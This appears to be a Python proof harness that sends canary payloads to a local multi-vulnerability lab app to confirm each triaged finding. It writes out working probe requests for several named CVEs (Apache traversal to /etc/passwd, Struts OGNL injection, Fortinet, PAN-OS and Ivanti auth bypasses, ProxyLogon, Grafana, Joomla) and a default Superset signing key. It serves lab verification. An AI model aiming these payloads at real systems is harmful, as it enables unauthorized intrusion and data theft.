"""Manual proof for every buildable row in LAB_TRIAGE.md.

Run after starting app.py:  python labs/multi-vuln-pilot-lab/prove.py
This is the "one proof per vulnerability before Udjat" gate. It only talks to
127.0.0.2:80 and prints PASS/FAIL per row; exit code 1 on any failure.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import http.client
import json
import os
import sys
import time

HOST, PORT = "127.0.0.2", int(os.environ.get("LAB_PROOF_PORT", "80"))
KEY = b"\x02\x01thisismyscretkey\x01\x02\\e\\y\\y\\h"
results: list[tuple[str, bool, str]] = []


def req(method: str, path: str, headers: dict | None = None, body: bytes = b""):
    conn = http.client.HTTPConnection(HOST, PORT, timeout=5)
    hdrs = dict(headers or {})
    if body:
        hdrs.setdefault("Content-Length", str(len(body)))
    conn.request(method, path, body=body, headers=hdrs)
    resp = conn.getresponse()
    data = resp.read()
    out = (resp.status, {k.lower(): v for k, v in resp.getheaders()}, data)
    conn.close()
    return out


def form(pairs: dict) -> tuple[dict, bytes]:
    import urllib.parse
    return ({"Content-Type": "application/x-www-form-urlencoded"},
            urllib.parse.urlencode(pairs).encode())


def check(name: str, fn):
    try:
        detail = fn()
        results.append((name, True, detail))
    except Exception as exc:  # noqa: BLE001 - proof harness
        results.append((name, False, f"{type(exc).__name__}: {exc}"))


def need(cond, msg):
    if not cond:
        raise AssertionError(msg)
    return msg


def login() -> str:
    h, body = form({"username": "alice", "password": "password"})
    status, hdrs, _ = req("POST", "/login", h, body)
    cookie = hdrs.get("set-cookie", "").split(";")[0]
    need(status == 302 and cookie.startswith("sid="), f"login {status} {cookie}")
    return cookie


def main() -> int:
    # 1 cache poisoning via unkeyed X-Forwarded-Host
    def p1():
        path = f"/?cb={int(time.time())}"
        h = {"X-Forwarded-Host": "canary.test"}
        s1, _, b1 = req("GET", path, h)
        s2, h2, b2 = req("GET", path)
        need(s1 == 200 and b"canary.test" in b1, "poisoned body missing canary")
        need(s2 == 200 and b"canary.test" in b2, "replay lost poisoned body")
        need(h2.get("x-cache") == "HIT", f"replay x-cache={h2.get('x-cache')}")
        return "poisoned, replay HIT"
    check("#1 cache poisoning (XFH)", p1)

    # 2 host-header password reset poisoning
    def p2():
        h, body = form({"username": "alice"})
        h["Host"] = "canary.test"
        status, _, _ = req("POST", "/forgot-password", h, body)
        _, _, state = req("GET", "/__lab/state")
        need(status == 200, f"status {status}")
        need(b"canary.test" in state, "mailbox link did not use Host")
        return "mailbox link carries canary.test"
    check("#2 host-header reset poisoning", p2)

    # 3 CSRF, cookie-only state change
    def p3():
        cookie = login()
        h, body = form({"email": "csrf@lab.test"})
        h["Cookie"] = cookie
        s, _, b = req("POST", "/profile/email", h, body)
        _, _, prof = req("GET", "/profile", {"Cookie": cookie})
        need(s == 200 and b"csrf@lab.test" in prof, "email unchanged")
        return "email changed with no token/Origin"
    check("#3 CSRF state change", p3)

    # 4 Apache traversal
    def p4():
        p = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
        s, _, b = req("GET", p)
        c, _, _ = req("GET", "/cgi-bin/")
        need(s == 200 and b"root:x:0:0" in b, f"traversal {s}")
        need(c == 403, f"control {c}")
        return "traversal 200 + fake passwd, control 403"
    check("#4 CVE-2021-41773 Apache", p4)

    # 5 Struts S2-045
    def p5():
        ct = ("%{#context['com.opensymphony.xwork2.dispatcher."
              "HttpServletResponse'].addHeader('X-Udjat-Struts',3007)}")
        s, h, _ = req("POST", "/struts/upload.action",
                      {"Content-Type": ct}, b"x")
        s0, h0, _ = req("POST", "/struts/upload.action",
                        {"Content-Type": "multipart/form-data"}, b"x")
        need(s == 200 and h.get("x-udjat-struts") == "3007", "header absent")
        need("x-udjat-struts" not in h0, "baseline also emitted header")
        return "canary header 3007, baseline clean"
    check("#5 CVE-2017-5638 Struts", p5)

    # 6 Spring4Shell binder error differential
    def p6():
        s, _, _ = req("GET", "/spring/?class.module.classLoader."
                      "DefaultAssertionStatus=nonsense")
        s0, _, _ = req("GET", "/spring/?name=demo")
        need(s == 400 and s0 == 200, f"binder {s} control {s0}")
        return "binder 400, control 200"
    check("#6 CVE-2022-22965 Spring4Shell", p6)

    # 7 Fortinet auth bypass
    def p7():
        s0, _, _ = req("GET", "/api/v2/cmdb/system/admin")
        f = "by=127.0.0.1;for=127.0.0.1;proto=http"
        s, _, _ = req("GET", "/api/v2/cmdb/system/admin", {"Forwarded": f})
        need(s0 == 401 and s == 200, f"plain {s0} bypass {s}")
        return "401 -> 200 with Forwarded"
    check("#7 CVE-2022-40684 Fortinet", p7)

    # 8 Grafana traversal
    def p8():
        s, _, b = req("GET", "/public/plugins/alertlist/../../../../../VERSION")
        s0, _, _ = req("GET", "/public/plugins/alertlist/plugin.json")
        need(s == 200 and b.strip() == b"8.2.6", f"VERSION {s} {b[:20]}")
        need(s0 == 200, "plugin.json control failed")
        return "VERSION 8.2.6 via traversal"
    check("#8 CVE-2021-43798 Grafana", p8)

    # 9 Ivanti auth bypass
    def p9():
        p = ("/api/v1/configuration/users/user-roles/user-role/rest-userrole1"
             "/web/web-bookmarks/bookmark")
        s, _, b = req("GET", p)
        need(s == 403 and b == b"", f"expected empty 403, got {s}")
        return "empty 403 signature"
    check("#9 CVE-2023-46805 Ivanti", p9)

    # 10 Joomla API config
    def p10():
        s, _, b = req("GET", "/api/index.php/v1/config/application?public=true")
        need(s == 200 and b"db_pass" in b, f"{s} {b[:40]}")
        return "200 JSON with synthetic creds"
    check("#10 CVE-2023-23752 Joomla", p10)

    # 11 Superset default key
    def p11():
        _, h, _ = req("GET", "/login/")
        raw = h.get("set-cookie", "")
        cookie = raw.split("session=", 1)[-1].split(";", 1)[0]
        parts = cookie.split(".")
        need(len(parts) == 3, f"cookie shape {cookie[:20]}")
        signed = f"{parts[0]}.{parts[1]}".encode()
        digest = base64.urlsafe_b64encode(
            hmac.new(KEY, signed, hashlib.sha1).digest()).rstrip(b"=").decode()
        need(hmac.compare_digest(digest, parts[2]), "signature not default key")
        return "session signed with published default key"
    check("#11 CVE-2023-27524 Superset", p11)

    # 12 PAN-OS auth bypass
    def p12():
        s0, h0, _ = req("GET", "/php/ztp_gate.php/.js.map")
        s, _, b = req("GET", "/php/ztp_gate.php/.js.map",
                      {"X-PAN-AUTHCHECK": "off"})
        need(s0 == 302, f"plain {s0}")
        need(s == 200 and b"Zero Touch Provisioning" in b, f"bypass {s}")
        return "302 -> 200 ZTP markers"
    check("#12 CVE-2024-0012 PAN-OS", p12)

    # 13 Exchange ProxyLogon SSRF shape
    def p13():
        _, h0, _ = req("GET", "/owa/auth/x.js")
        h = {"Cookie": "X-AnonResource=true; X-AnonResource-Backend=localhost"}
        s, hdrs, _ = req("GET", "/owa/auth/x.js", h)
        need("x-calculatedbetarget" not in h0, "baseline leaked header")
        need(s == 500 and hdrs.get("x-calculatedbetarget") == "localhost",
             f"{s} {hdrs.get('x-calculatedbetarget')}")
        return "500 + X-CalculatedBETarget on anon-resource cookie"
    check("#13 CVE-2021-26855 Exchange", p13)

    # 14 CRLF response splitting
    def p14():
        p = "/oauth/callback?next=x%0d%0aSet-Cookie:%20udjat-crlf-confirm=confirm-only"
        s, h, _ = req("GET", p)
        need(s < 400, f"status {s}")
        need("udjat-crlf-confirm" in h.get("set-cookie", ""), "canary cookie absent")
        return "injected Set-Cookie canary present"
    check("#14 CRLF response splitting", p14)

    # 16 cache deception
    def p16():
        cookie = login()
        _, _, acct = req("GET", "/account", {"Cookie": cookie})
        s, h, css = req("GET", "/account.css", {"Cookie": cookie})
        need(b"ACCOUNT-SECRET-MARKER" in acct, "account marker missing")
        need(s == 200 and b"ACCOUNT-SECRET-MARKER" in css, f"css {s}")
        need("public" in h.get("cache-control", ""), "not cacheable")
        return "authenticated body served at .css and cacheable"
    check("#16 cache deception", p16)

    # 17 actuator
    def p17():
        s, _, b = req("GET", "/actuator")
        s2, _, _ = req("HEAD", "/actuator/env")
        need(s == 200 and b"heapdump" in b and b"env" in b, "links missing")
        need(s2 == 200, f"env HEAD {s2}")
        return "_links env/heapdump/mappings, env 200"
    check("#17 actuator exposure", p17)

    # 18 reset enumeration
    def p18():
        h, body = form({"email": "alice@lab.test"})
        s1, _, b1 = req("POST", "/password-reset", h, body)
        h2, body2 = form({"email": "nobody@lab.test"})
        s2, _, b2 = req("POST", "/password-reset", h2, body2)
        need(s1 == 200 and s2 == 200, "status")
        need(b1 != b2, "responses identical")
        return "known vs unknown differ"
    check("#18 reset enumeration", p18)

    # 19 XFF bypass
    def p19():
        s0, _, _ = req("GET", "/internal/reports")
        s, _, b = req("GET", "/internal/reports", {"X-Forwarded-For": "127.0.0.1"})
        need(s0 == 403 and s == 200 and b"INTERNAL-REPORT" in b, f"{s0}/{s}")
        return "403 -> 200 with XFF"
    check("#19 XFF internal bypass", p19)

    # 20 X-Original-Url bypass
    def p20():
        s0, _, _ = req("GET", "/admin")
        s, _, b = req("GET", "/admin", {"X-Original-Url": "/admin"})
        need(s0 == 403 and s == 200 and b"admin panel" in b, f"{s0}/{s}")
        return "403 -> 200 with X-Original-Url"
    check("#20 X-Original-Url bypass", p20)

    # 21/24 git config
    def p21():
        s, _, b = req("GET", "/.git/config")
        need(s == 200 and b"[core]" in b and b"repositoryformatversion" in b,
             f"{s}")
        return "200 with [core] + repositoryformatversion"
    check("#21/#24 exposed .git/config", p21)

    # 22 unauth protected endpoint
    def p22():
        s, _, b = req("GET", "/dashboard/tickets")
        need(s == 200 and b"ticket 1" in b and b"password" not in b.lower(), f"{s}")
        return "anonymous 200 ticket list, no password form"
    check("#22 unauth protected endpoint", p22)

    # 23/33 directory listing
    def p23():
        s, _, b = req("GET", "/files/")
        need(s == 200 and b"Index of /files/" in b, f"{s}")
        return "Index of /files/ with entries"
    check("#23/#33 directory listing", p23)

    # 25 .env
    def p25():
        s, _, b = req("GET", "/.env")
        need(s == 200 and b"DB_PASSWORD=" in b, f"{s}")
        return "200 with synthetic KEY= lines"
    check("#25 exposed .env", p25)

    # 26 missing security headers
    def p26():
        s, h, _ = req("GET", "/plain")
        missing = [k for k in ("content-security-policy", "x-frame-options",
                               "x-content-type-options", "strict-transport-security")
                   if k not in h]
        need(s == 200 and len(missing) >= 3, f"missing={missing}")
        return f"missing {len(missing)}/4 baseline headers"
    check("#26 missing security headers", p26)

    # 27 cookie flags
    def p27():
        _, h, _ = req("GET", "/login")
        raw = h.get("set-cookie", "")
        need("sid=" in raw, "no sid")
        need("httponly" not in raw.lower() and "secure" not in raw.lower(),
             "flags present")
        return "sid without HttpOnly/Secure"
    check("#27 cookie flags", p27)

    # 28 username enumeration
    def p28():
        h, b = form({"username": "alice", "password": "wrong"})
        _, _, known = req("POST", "/login", h, b)
        h2, b2 = form({"username": "nobody", "password": "wrong"})
        _, _, unknown = req("POST", "/login", h2, b2)
        need(known != unknown, "responses identical")
        return "invalid-password vs unknown-user differ"
    check("#28 username enumeration", p28)

    # 29 IDOR
    def p29():
        cookie = login()
        s1, _, b1 = req("GET", "/api/users/1", {"Cookie": cookie})
        s2, _, b2 = req("GET", "/api/users/2", {"Cookie": cookie})
        need(s1 == 200 and s2 == 200 and b1 != b2, f"{s1}/{s2}")
        return "both users readable under one session"
    check("#29 IDOR reachability", p29)

    # 31 verbose error
    def p31():
        s, _, b = req("GET", "/debug/error")
        need(s == 500 and b"Traceback (most recent call last)" in b, f"{s}")
        return "500 with Python traceback marker"
    check("#31 stack trace disclosure", p31)

    # 32 XPath differential
    def p32():
        s0, _, _ = req("GET", "/search?q=alice")
        s, _, b = req("GET", "/search?q=alice%27")
        need(s0 == 200 and s == 500 and b"XPathException" in b, f"{s0}/{s}")
        return "normal 200, quote 500 XPathException"
    check("#32 XPath injection", p32)

    width = max(len(n) for n, _, _ in results)
    for name, ok, detail in results:
        print(f"{'PASS' if ok else 'FAIL'}  {name:<{width}}  {detail}")
    failed = [n for n, ok, _ in results if not ok]
    print(f"\n{len(results) - len(failed)}/{len(results)} proofs passed")
    if failed:
        print("failed:", ", ".join(failed))
        return 1
    print("SKIP  #15 subdomain takeover: requires real DNS/provider control")
    return 0


if __name__ == "__main__":
    sys.exit(main())
